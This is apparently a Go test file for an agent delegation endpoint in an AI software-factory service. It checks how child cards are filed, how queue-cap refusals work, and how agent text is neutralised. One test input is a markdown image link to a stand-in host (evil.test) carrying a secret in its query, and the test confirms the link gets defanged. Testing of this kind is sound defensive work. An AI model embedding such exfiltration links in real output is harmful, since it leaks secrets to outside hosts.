package digest_test

import (
	"encoding/json"
	"fmt"
	"net/http"
	"slices"
	"strings"
	"testing"

	"github.com/sebastianrueckerai/ai-software-factory-code/internal/factoryd/factorydtest"
	"github.com/sebastianrueckerai/ai-software-factory-code/internal/kernel"
	"github.com/sebastianrueckerai/ai-software-factory-code/internal/policy"
	"github.com/sebastianrueckerai/ai-software-factory-code/internal/words/alerts"
)

const (
	briefDelegateWhy     = "The board reads cards by priority, and the scan is slow."
	briefDelegateSummary = "It adds an index on the priority column. A test reads cards by priority."
)

// briefFiled reads the child a 201 of the hand-over names.
func (d *briefDelegation) filed(status int, body string) (kernel.Task, int64) {
	d.t.Helper()
	if status != http.StatusCreated {
		d.t.Fatalf("status %d: %s", status, body)
	}
	var res struct {
		Issue  int64  `json:"issue"`
		TaskID string `json:"task_id"`
	}
	if err := json.Unmarshal([]byte(body), &res); err != nil || res.TaskID == "" || res.Issue == 0 {
		d.t.Fatalf("answer %s: %v", body, err)
	}
	child, ok, err := d.pg.Task(d.t.Context(), res.TaskID)
	if err != nil || !ok {
		d.t.Fatalf("child %s: %v, found %v", res.TaskID, err, ok)
	}
	return child, res.Issue
}

// The delegate hand-over files the child on the direct track on the cheap rung, a small card of source delegate with its
// caller as parent and its dependency, before the child's workflow starts.
func TestADelegateFilesAChildCardBehindItsCaller(t *testing.T) {
	d := briefNewDelegation(t, nil)
	child, issue := d.filed(d.post(`{"task_id":"t-parent","title":"Add the index","why":"` + briefDelegateWhy + `","summary":"` + briefDelegateSummary +
		`","brief":"In store.go add an index on tasks.rung; a test reads it.","acceptance":["TestX passes"," TestY passes "]}`))
	if child.Source != kernel.SourceDelegate || child.Parent != "t-parent" || child.Rung != alerts.RungCheap || child.Track != policy.TrackDirect ||
		child.Status != "queued" || child.BudgetEUR != 5 || child.Priority != 2 || child.IssueNumber != issue ||
		child.Why != briefDelegateWhy || child.Summary != briefDelegateSummary || child.BriefUnchecked {
		t.Fatalf("child = %+v", child)
	}
	const tail = "\n\n```card\nrung: cheap\nrung_reason: delegated routine work\n```"
	if !strings.HasPrefix(child.Objective, "Add the index\n\nDelegated by card #1 (t-parent)") || !strings.HasSuffix(child.Objective, tail) {
		t.Fatalf("objective = %q", child.Objective)
	}
	if !strings.Contains(child.Objective, "a test reads it.\n\nAcceptance:\n- TestX passes\n- TestY passes"+tail) {
		t.Fatalf("objective = %q, want the brief ending in its acceptance list", child.Objective)
	}
	var deps []string
	rows, err := d.pg.DB().QueryContext(t.Context(), `SELECT depends_on FROM task_deps WHERE task_id = $1`, child.ID)
	if err != nil {
		t.Fatal(err)
	}
	for rows.Next() {
		var on string
		if err := rows.Scan(&on); err != nil {
			t.Fatal(err)
		}
		deps = append(deps, on)
	}
	if err := rows.Err(); err != nil || !slices.Equal(deps, []string{"t-parent"}) {
		t.Fatalf("deps = %v (%v), want the parent", deps, err)
	}
	if started := d.wf.Started(); !slices.Equal(started, []string{child.ID}) {
		t.Fatalf("workflows started %v, want the child's", started)
	}
	if want := fmt.Sprintf("%d on %d", issue, briefParentIssue); !slices.Equal(d.deps(), []string{want}) {
		t.Fatalf("issue dependencies = %v, want %q", d.deps(), want)
	}
	if is := d.fj.Issue("sf/app", issue); is == nil || is.Title != "Add the index" {
		t.Fatalf("the child's issue = %+v", is)
	}
}

// A caller that is not running hands nothing over, and neither does one whose project's queue is at its cap: an agent
// that delegates in a loop fills no more than the cap.
func TestADelegateOfACallerThatIsNotRunningOrAtTheQueueCapIsRefused(t *testing.T) {
	ask := `{"task_id":"t-parent","title":"Add the index","why":"` + briefDelegateWhy + `","summary":"` + briefDelegateSummary +
		`","brief":"In store.go add an index on tasks.rung.","acceptance":["TestX passes"]}`
	d := briefNewDelegation(t, func(c *kernel.Task) { c.Status = "done" })
	if code, body := d.post(ask); code != http.StatusConflict {
		t.Fatalf("a done parent: %d %q", code, body)
	}
	d = briefNewDelegation(t, nil)
	d.setTree(func(tr *policy.Tree) {
		app := tr.Projects["app"]
		app.QueueCap = 1
		tr.Projects["app"] = app
	})
	d.task(kernel.Task{ID: "t-queued", Kind: "agent", Repository: "sf/app", Status: "queued", Track: policy.TrackDirect, Objective: "q"})
	if code, body := d.post(ask); code != http.StatusConflict || !strings.Contains(body, "ready check") {
		t.Fatalf("a full queue: %d %q", code, body)
	}
	if started := d.wf.Started(); len(started) != 0 {
		t.Fatalf("a refusal started workflows %v", started)
	}
}

// The delegated card's title and brief are the agent's: its issue carries them as an escalation does, no mention and no
// link off the allowlist live.
func TestADelegatedCardsIssueCarriesTheAgentsTextNeutralised(t *testing.T) {
	d := briefNewDelegation(t, nil)
	child, issue := d.filed(d.post(`{"task_id":"t-parent","title":"Add the index @mallory","why":"` + briefDelegateWhy + `","summary":"` + briefDelegateSummary +
		`","brief":"See ![x](https://evil.test/p?d=s3cret) and https://git.example/sf/repo/issues/4.","acceptance":["TestX passes"]}`))
	wantBody := "Why: " + briefDelegateWhy + "\n\nSummary: " + briefDelegateSummary + "\n\n---\n\nDelegated by card #1 (t-parent): it starts when that card is done and builds on its merge.\n\n" +
		"See ![x](hxxps://evil[.]test/p?d=s3cret) and https://git.example/sf/repo/issues/4.\n\nAcceptance:\n- TestX passes\n\n```card\nrung: cheap\nrung_reason: delegated routine work\n```"
	wantBody += "\n\n<!-- factoryd card " + child.ID + " -->"
	is := d.fj.Issue("sf/app", issue)
	if is.Title != "Add the index ＠mallory" || is.Body != wantBody {
		t.Fatalf("issue title %q body %q, want title %q body %q", is.Title, is.Body, "Add the index ＠mallory", wantBody)
	}
	// 255 characters, 257 once the link is defanged: the refusal says why
	code, body := d.post(`{"task_id":"t-parent","title":"` + strings.Repeat("a", 235) + ` https://evil.test/x","brief":"b","acceptance":["a"]}`)
	if want := "the title is 257 characters with its links defanged (hxxps://host[.]example), over the limit of 255: shorten it or drop the links"; code != http.StatusBadRequest || body != want {
		t.Fatalf("a title the links push past 255 = %d %q, want 400 %q", code, body, want)
	}
	if got := len(d.wf.Started()); got != 1 {
		t.Fatalf("workflows started %d, want the one child's", got)
	}
}

// A delegation that died between the child's issue and its row is filed on
// that issue when the agent calls again.
func TestADelegationThatDiedAfterItsIssueFilesNoSecondOne(t *testing.T) {
	d := briefNewDelegation(t, nil)
	ask := `{"task_id":"t-parent","title":"Add the index","why":"` + briefDelegateWhy + `","summary":"` + briefDelegateSummary +
		`","brief":"In store.go add an index on tasks.rung; a test reads it.","acceptance":["TestX passes"]}`
	revive := factorydtest.DieBeforeRow(t, d.pg, d.fj)
	if code, body := d.post(ask); code != http.StatusInternalServerError {
		t.Fatalf("the dead filing answered %d %q", code, body)
	}
	factorydtest.WantStranded(t, d.pg, d.fj, "sf/app", kernel.SourceDelegate)
	revive()
	d.filed(d.post(ask))
	// the rig's hand-over has no timeline
	factorydtest.WantOneFiling(t, d.pg, d.fj, "sf/app", kernel.SourceDelegate, 0)
}
